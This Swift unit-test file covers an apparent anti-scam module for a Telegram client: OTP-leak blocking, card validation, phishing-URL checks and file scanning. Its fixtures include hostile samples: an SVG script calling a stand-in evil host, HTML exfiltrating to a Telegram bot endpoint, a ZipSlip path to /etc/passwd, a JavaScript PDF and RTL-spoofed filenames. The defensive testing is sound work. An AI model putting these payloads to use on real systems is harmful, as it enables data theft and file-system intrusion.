import XCTest
@testable import SafegramCore

final class SafegramCoreTests: XCTestCase {

    override func setUp() {
        super.setUp()
        SafegramLinkSecurity.shared.clearActiveOtpsForTesting()
    }

    func testUzcardAndHumoValidationAndBinLookup() {
        // Valid Luhn Humo card (Xalq Banki 986019)
        let validHumo = "9860 1901 1066 7697"
        XCTAssertTrue(SafegramBankManager.isValidBankCard(validHumo))
        let matches = SafegramBankManager.findCardMatches(in: "Menga shu kartaga tashlab bering: \(validHumo) rahmat")
        XCTAssertEqual(matches.count, 1)
        XCTAssertEqual(matches.first?.cardSystem, "HUMO")
        XCTAssertEqual(matches.first?.bankName, "Xalq Banki")

        // Reject zero-tail placeholder even if Luhn matches
        XCTAssertFalse(SafegramBankManager.isValidBankCard("8600 0000 0000 0006"))
        // Reject invalid Luhn typo
        XCTAssertFalse(SafegramBankManager.isValidBankCard("9860 1901 1066 7696"))
    }

    func testTelegram777000OtpProtectionBlocksLeakage() {
        let now = Date()
        let serviceMsg = "Login code: 58392. Do not give this code to anyone, even if they say they are from Telegram!"
        let code = SafegramLinkSecurity.shared.inspectIncomingServiceMessage(
            peerId: 777000,
            text: serviceMsg,
            messageDate: now.addingTimeInterval(-30),
            now: now
        )
        XCTAssertEqual(code, "58392")

        // Attempt to send plain or spaced/hyphenated OTP to a scam bot/person -> MUST BLOCK
        XCTAssertTrue(SafegramLinkSecurity.shared.shouldBlockOutgoingTextForOtpLeak(
            outgoingText: "Mana kod: 58-392",
            targetPeerId: 123456789,
            savedMessagesPeerId: 999999,
            now: now
        ))

        // Allowed in Saved Messages (self peer)
        XCTAssertFalse(SafegramLinkSecurity.shared.shouldBlockOutgoingTextForOtpLeak(
            outgoingText: "58392",
            targetPeerId: 999999,
            savedMessagesPeerId: 999999,
            now: now
        ))
    }

    func testIosFileShieldBlocksMobileconfigAndGuardsApkForwarding() {
        // 1. iOS Configuration / MDM Profile (.mobileconfig) -> Strictly blocked on iOS
        let profileVerdict = SafegramFileShield.shared.inspectFile(
            fileName: "Free_Unlimited_VPN.mobileconfig",
            mimeType: "application/x-apple-aspen-config"
        )
        XCTAssertTrue(profileVerdict.isHazardous)
        XCTAssertTrue(profileVerdict.blockOpenOnIos)
        XCTAssertEqual(profileVerdict.kind, .iosConfigProfile)

        // 2. Plain .apk on iOS is NOT blocked by default (iOS-only shields keep UX unobstructed)
        let plainApkVerdict = SafegramFileShield.shared.inspectFile(
            fileName: "device-simulator.apk",
            mimeType: "application/vnd.android.package-archive"
        )
        XCTAssertFalse(plainApkVerdict.isHazardous)

        // 3. Disguised APK renamed to ".jpg" with ZIP + classes.dex magic bytes -> Caught only if optional forward guard is enabled
        SafegramConfig.shared.isApkForwardGuardEnabled = true
        defer { SafegramConfig.shared.isApkForwardGuardEnabled = false }
        var fakeJpgApk = Data([0x50, 0x4B, 0x03, 0x04])
        fakeJpgApk.append(Data("classes.dex AndroidManifest.xml".utf8))
        let apkVerdict = SafegramFileShield.shared.inspectFile(
            fileName: "Toy_taklifnomasi.jpg",
            mimeType: "image/jpeg",
            fileDataPrefix: fakeJpgApk
        )
        XCTAssertTrue(apkVerdict.isHazardous)
        XCTAssertFalse(apkVerdict.blockOpenOnIos)
        XCTAssertTrue(apkVerdict.blockForwardToOthers)
        XCTAssertEqual(apkVerdict.kind, .crossPlatformMalware)
    }

    func testPhishingDomainAndBrandImpersonationDetection() {
        XCTAssertFalse(SafegramLinkSecurity.shared.inspectUrl("https://my.click.uz/clickp2p/1234").isDangerous)
        XCTAssertFalse(SafegramLinkSecurity.shared.inspectUrl("https://openbudget.uz/boards").isDangerous)

        XCTAssertTrue(SafegramLinkSecurity.shared.inspectUrl("https://openbudget-ovoz-bonus.xyz/login").isDangerous)
        XCTAssertTrue(SafegramLinkSecurity.shared.inspectUrl("https://uzumbank-aksiya.uz/card").isDangerous)
        XCTAssertTrue(SafegramLinkSecurity.shared.inspectUrl("http://185.220.101.44/auth").isDangerous)
    }

    func testPhotoScamDetectorMultilingualCategories() {
        let fakeFine = SafegramPhotoShield.analyzeRecognizedText(
            "IIV OGOHLANTIRISHI: Sizga 1 200 000 so'm jarima yozildi. 24 soat ichida to'lash uchun ilovani yuklab oling!"
        )
        XCTAssertTrue(fakeFine.isScam)
        XCTAssertEqual(fakeFine.category, .fakeGovFine)

        let fakePrize = SafegramPhotoShield.analyzeRecognizedText(
            "Tabriklaymiz! Siz 10 mln so'm yutuq egasi bo'ldingiz! Yutuqni olish uchun karta raqam va sms kod kiriting"
        )
        XCTAssertTrue(fakePrize.isScam)
        XCTAssertEqual(fakePrize.category, .fakePrize)

        let ordinaryReceipt = SafegramPhotoShield.analyzeRecognizedText(
            "Korzinka xarid cheki: Non 4 000 so'm, Sut 12 000 so'm. Xaridingiz uchun rahmat!"
        )
        XCTAssertFalse(ordinaryReceipt.isScam)
    }

    func testHiddenChatsVaultPasscodeHashing() {
        let ud = UserDefaults(suiteName: "org.safegram.tilav.test.\(UUID().uuidString)")!
        let vault = SafegramHiddenChatsManager(defaults: ud)
        XCTAssertFalse(vault.isPasscodeConfigured)
        vault.setupPasscode("2580")
        XCTAssertTrue(vault.isPasscodeConfigured)
        XCTAssertFalse(vault.verifyPasscode("0000"))
        XCTAssertTrue(vault.verifyPasscode("2580"))
    }

    func testRemoteBankConfigMappingAndSyncResponseDecoding() throws {
        let bankJson = """
        [
          {
            "id": "b1",
            "name": "Click Up",
            "packageName": "com.click.pay",
            "scheme": "clickuz://p2p?card={card}",
            "iosScheme": "clickup://",
            "iosUrlTemplate": "https://my.click.uz/clickp2p/{card}",
            "order": 1,
            "enabled": true
          },
          {
            "id": "b2",
            "name": "Disabled Bank",
            "scheme": "disabled://",
            "order": 2,
            "enabled": false
          }
        ]
        """
        let remoteBanks = try JSONDecoder().decode([SafegramRemoteBankConfig].self, from: Data(bankJson.utf8))
        let mapped = remoteBanks.compactMap { $0.toIosBankApp() }
        XCTAssertEqual(mapped.count, 1)
        XCTAssertEqual(mapped.first?.name, "Click Up")
        XCTAssertEqual(mapped.first?.urlSchemeCheck, "clickup://")
        XCTAssertEqual(mapped.first?.p2pUrlTemplate, "https://my.click.uz/clickp2p/{card}")

        let rulesJson = """
        {
          "modified": true,
          "version": "v42",
          "rules": [
            {
              "id": "r1",
              "sha256Hash": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
              "threatName": "Test Trojan",
              "severity": "HIGH",
              "action": "BLOCK_AND_DELETE",
              "enabled": true
            }
          ]
        }
        """
        let rulesResp = try JSONDecoder().decode(SafegramRulesResponse.self, from: Data(rulesJson.utf8))
        XCTAssertTrue(rulesResp.modified)
        XCTAssertEqual(rulesResp.version, "v42")
        XCTAssertEqual(rulesResp.rules.count, 1)

        SafegramFileShield.shared.applyRemoteRules(rulesResp.rules)
        let verdict = SafegramFileShield.shared.inspectFile(
            fileName: "doc.pdf",
            fullFileHashHex: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
        )
        XCTAssertTrue(verdict.isHazardous)
        XCTAssertEqual(verdict.kind, .blacklistedHash)
    }

    func testConfigForceReadAndDownloadBoosterDefaults() {
        let ud = UserDefaults(suiteName: "org.safegram.tilav.cfgtest.\(UUID().uuidString)")!
        let cfg = SafegramConfig(defaults: ud)
        XCTAssertTrue(cfg.isAutoMarkReadOnReplyEnabled)
        XCTAssertEqual(cfg.downloadBoosterMode, .normal)
        XCTAssertEqual(cfg.downloadBoosterMode.parallelParts, 8)
        cfg.downloadBoosterMode = .turbo
        XCTAssertEqual(cfg.downloadBoosterMode.parallelParts, 16)

        cfg.markPeerForceReadOnce(555001)
        XCTAssertTrue(cfg.consumeForceReadPeer(555001))
        XCTAssertFalse(cfg.consumeForceReadPeer(555001))
    }

    func testObfuscatedOtpVariantsAndNewLoginExclusion() {
        let now = Date()
        // New login alert must NOT be treated as an active OTP
        let newLogin = "New login. We detected a login into your account from device 58392."
        XCTAssertNil(SafegramLinkSecurity.shared.inspectIncomingServiceMessage(
            peerId: 777000,
            text: newLogin,
            messageDate: now.addingTimeInterval(-10),
            now: now
        ))

        // Record real 777000 login code
        let code = SafegramLinkSecurity.shared.inspectIncomingServiceMessage(
            peerId: 777000,
            text: "Login code: 56262. Do not give this code to anyone!",
            messageDate: now.addingTimeInterval(-15),
            now: now
        )
        XCTAssertEqual(code, "56262")

        // Reversed
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "teskari: 26265", now: now))
        // Interleaved letters & emoji keycaps & zero-width spaces
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "5a6b2c6d2", now: now))
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "5️⃣6️⃣2️⃣6️⃣2️⃣", now: now))
        // Fullwidth digits
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "５６２６２", now: now))
        // Spelled out in Uzbek, Russian, and English
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "besh olti ikki olti ikki", now: now))
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "пять шесть два шесть два", now: now))
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "five six two six two", now: now))
        // Base64 encoded ("56262" -> "NTYyNjI=")
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "token=NTYyNjI=", now: now))
    }

    func testSpoofedLinksShortenersAndMaliciousDocuments() {
        // Spoofed display URL
        let spoof = SafegramLinkSecurity.shared.inspectDisplayedUrl(
            displayText: "https://my.gov.uz/check",
            actualUrl: "https://my-gov-verify.com/steal"
        )
        XCTAssertTrue(spoof.isDangerous)
        XCTAssertEqual(spoof.reasonCode, "SPOOFED_DISPLAY_URL")

        // `@` userinfo deception
        let atSpoof = SafegramLinkSecurity.shared.inspectUrl("https://telegram.org@evil-site.com/auth")
        XCTAssertTrue(atSpoof.isDangerous)
        XCTAssertEqual(atSpoof.reasonCode, "USERINFO_AT_SPOOF")

        // Plain email addresses (e.g. inside 777000 login screenshot) must NOT trigger phishing false positive
        let plainEmail = SafegramLinkSecurity.shared.inspectUrl("sh*************0@gmail.com")
        XCTAssertFalse(plainEmail.isDangerous)
        let mailtoEmail = SafegramLinkSecurity.shared.inspectUrl("mailto:user@gmail.com")
        XCTAssertFalse(mailtoEmail.isDangerous)
        let otpShotText = "Login code: 97183. Do not give this code to anyone, even if they say they are from Telegram! This code was also sent to your email sh*************0@gmail.com."
        XCTAssertFalse(SafegramPhotoShield.analyzeRecognizedText(otpShotText).isScam)
        XCTAssertTrue(SafegramLinkSecurity.looksLikeTelegramOtpScreenshotText(otpShotText))

        // Shortener detection
        XCTAssertTrue(SafegramLinkSecurity.shared.isShortenerUrl("https://bit.ly/3xyz"))
        XCTAssertFalse(SafegramLinkSecurity.shared.isShortenerUrl("https://safegram.uz"))

        // Unicode RTL spoofing & double extension
        let rtlVerdict = SafegramFileShield.shared.inspectFile(fileName: "photo_\u{202E}gpj.apk")
        XCTAssertTrue(rtlVerdict.isHazardous)
        XCTAssertEqual(rtlVerdict.kind, .maliciousDocument)

        let doubleExt = SafegramFileShield.shared.inspectFile(fileName: "Jarima_IIV.pdf.mobileconfig")
        XCTAssertTrue(doubleExt.isHazardous)
        XCTAssertEqual(doubleExt.kind, .maliciousDocument)

        // PDF with /JavaScript
        let badPdf = SafegramFileShield.shared.inspectFile(
            fileName: "invoice.pdf",
            mimeType: "application/pdf",
            fileDataPrefix: Data("%PDF-1.7\n1 0 obj << /JavaScript (alert(1)) >> endobj".utf8)
        )
        XCTAssertTrue(badPdf.isHazardous)
        XCTAssertEqual(badPdf.kind, .maliciousDocument)

        // SVG with <script>
        let badSvg = SafegramFileShield.shared.inspectFile(
            fileName: "banner.svg",
            mimeType: "image/svg+xml",
            fileDataPrefix: Data("<svg><script>fetch('https://evil.xyz')</script></svg>".utf8)
        )
        XCTAssertTrue(badSvg.isHazardous)
        XCTAssertEqual(badSvg.kind, .maliciousDocument)

        // HTML Telegram bot exfiltration
        let badHtml = SafegramFileShield.shared.inspectFile(
            fileName: "prize.html",
            mimeType: "text/html",
            fileDataPrefix: Data("<script>fetch('https://api.telegram.org/bot123:abc/sendMessage')</script>".utf8)
        )
        XCTAssertTrue(badHtml.isHazardous)
        XCTAssertEqual(badHtml.kind, .maliciousDocument)

        // ZIP ZipSlip traversal
        var zipSlip = Data([0x50, 0x4B, 0x03, 0x04])
        zipSlip.append(Data("../../etc/passwd".utf8))
        let badZip = SafegramFileShield.shared.inspectFile(
            fileName: "docs.zip",
            mimeType: "application/zip",
            fileDataPrefix: zipSlip
        )
        XCTAssertTrue(badZip.isHazardous)
        XCTAssertEqual(badZip.kind, .maliciousDocument)
    }

    func testPaymentCoercionHeuristics() {
        XCTAssertTrue(SafegramBankManager.isPaymentRequestSuspicious(in: "Shoshilinch kasalxonadaman, ertaga qaytaraman qarz berib tur"))
        XCTAssertTrue(SafegramBankManager.isPaymentRequestSuspicious(in: "Срочно одолжи денег, авария!"))
        XCTAssertFalse(SafegramBankManager.isPaymentRequestSuspicious(in: "Salom, tushlik uchun rahmat"))
    }

    func testHiddenVaultDecoyPasscodeLockoutAndHistoryPersistence() {
        let suite = "org.safegram.tilav.vaulttest.\(UUID().uuidString)"
        let ud = UserDefaults(suiteName: suite)!
        let vault = SafegramHiddenChatsManager(defaults: ud, keychainService: suite)

        vault.setupPasscode("2580")
        XCTAssertFalse(vault.setupDecoyPasscode("2580")) // Decoy must differ from real
        XCTAssertTrue(vault.setupDecoyPasscode("0000"))

        vault.lockVault()
        XCTAssertEqual(vault.vaultState, .locked)
        XCTAssertEqual(vault.evaluatePasscode("0000"), .unlockedDecoy)
        XCTAssertTrue(vault.isDecoyModeActive)

        vault.lockVault()
        XCTAssertEqual(vault.evaluatePasscode("2580"), .unlockedReal)
        XCTAssertFalse(vault.isDecoyModeActive)

        // 5 consecutive wrong attempts trigger 30s lockout
        let t0 = Date()
        for _ in 0..<5 {
            XCTAssertEqual(vault.evaluatePasscode("9999", now: t0), .locked)
        }
        XCTAssertGreaterThan(vault.remainingLockoutSeconds(now: t0.addingTimeInterval(5)), 20)
        // Even real passcode is blocked during lockout
        XCTAssertEqual(vault.evaluatePasscode("2580", now: t0.addingTimeInterval(5)), .locked)
        // Unlocks after 30s
        XCTAssertEqual(vault.evaluatePasscode("2580", now: t0.addingTimeInterval(35)), .unlockedReal)

        // Protected peers cannot be hidden
        XCTAssertFalse(vault.canHidePeer(peerRawId: 777000, selfRawId: 111))
        XCTAssertFalse(vault.canHidePeer(peerRawId: 888000, selfRawId: 111))
        XCTAssertFalse(vault.canHidePeer(peerRawId: 111, selfRawId: 111))
        XCTAssertTrue(vault.canHidePeer(peerRawId: 222, selfRawId: 111))

        // History manager user-delete tracking
        let hist = SafegramHistoryManager(defaults: ud)
        hist.markUserDeleted(peerId: 1001, messageId: 77)
        XCTAssertTrue(hist.isUserDeleted(peerId: 1001, messageId: 77))
        hist.removeUserDeleted(peerId: 1001, messageId: 77)
        XCTAssertFalse(hist.isUserDeleted(peerId: 1001, messageId: 77))
    }

    func testPhotoLensEntitiesAndSmartBlurPiiDetection() {
        let lines = [
            "Karta: 9860 1901 1066 7697",
            "Telefon: +998 90 123 45 67",
            "Aloqa: @tilav_channel va info@safegram.uz",
            "Sayt: https://safegram.uz va https://openbudget-ovoz.xyz/win"
        ]
        let entities = SafegramLensEntityExtractor.extractEntities(from: lines)
        XCTAssertTrue(entities.contains { $0.kind == .bankCard && $0.normalizedValue == "9860190110667697" })
        XCTAssertTrue(entities.contains { $0.kind == .phone && $0.normalizedValue == "+998901234567" })
        XCTAssertTrue(entities.contains { $0.kind == .username && $0.normalizedValue == "tilav_channel" })
        XCTAssertTrue(entities.contains { $0.kind == .email && $0.normalizedValue == "info@safegram.uz" })
        XCTAssertTrue(entities.contains { $0.kind == .url && $0.isDangerous })

        let box = CGRect(x: 0.1, y: 0.2, width: 0.5, height: 0.05)
        let regions: [SafegramRecognizedRegion] = [
            SafegramRecognizedRegion(text: "Pasport: AA1234567", normalizedBoundingBox: box, isSensitiveCardOrOtp: false),
            SafegramRecognizedRegion(text: "JSHSHIR: 31504991234567", normalizedBoundingBox: box, isSensitiveCardOrOtp: false),
            SafegramRecognizedRegion(text: "Hisob: 20208000100123456789", normalizedBoundingBox: box, isSensitiveCardOrOtp: false),
            SafegramRecognizedRegion(text: "CVV: 482", normalizedBoundingBox: box, isSensitiveCardOrOtp: false),
            SafegramRecognizedRegion(text: "IFUT: 62010 OKED: 12345678901234", normalizedBoundingBox: box, isSensitiveCardOrOtp: false)
        ]
        let sensitive = SafegramLensEntityExtractor.extractSensitiveRegions(from: regions, activeOtps: [])
        XCTAssertTrue(sensitive.contains { $0.kind == .uzPassport && $0.matchedText == "AA1234567" })
        XCTAssertTrue(sensitive.contains { $0.kind == .pinflJshshir14 && $0.matchedText == "31504991234567" })
        XCTAssertTrue(sensitive.contains { $0.kind == .uzBankAccount20 && $0.matchedText == "20208000100123456789" })
        XCTAssertTrue(sensitive.contains { $0.kind == .cvvCvc && $0.matchedText == "482" })
        // Public tax codes (IFUT / OKED) must NOT be flagged as PINFL or OTP
        XCTAssertFalse(sensitive.contains { $0.matchedText == "62010" || $0.matchedText == "12345678901234" })
    }
}
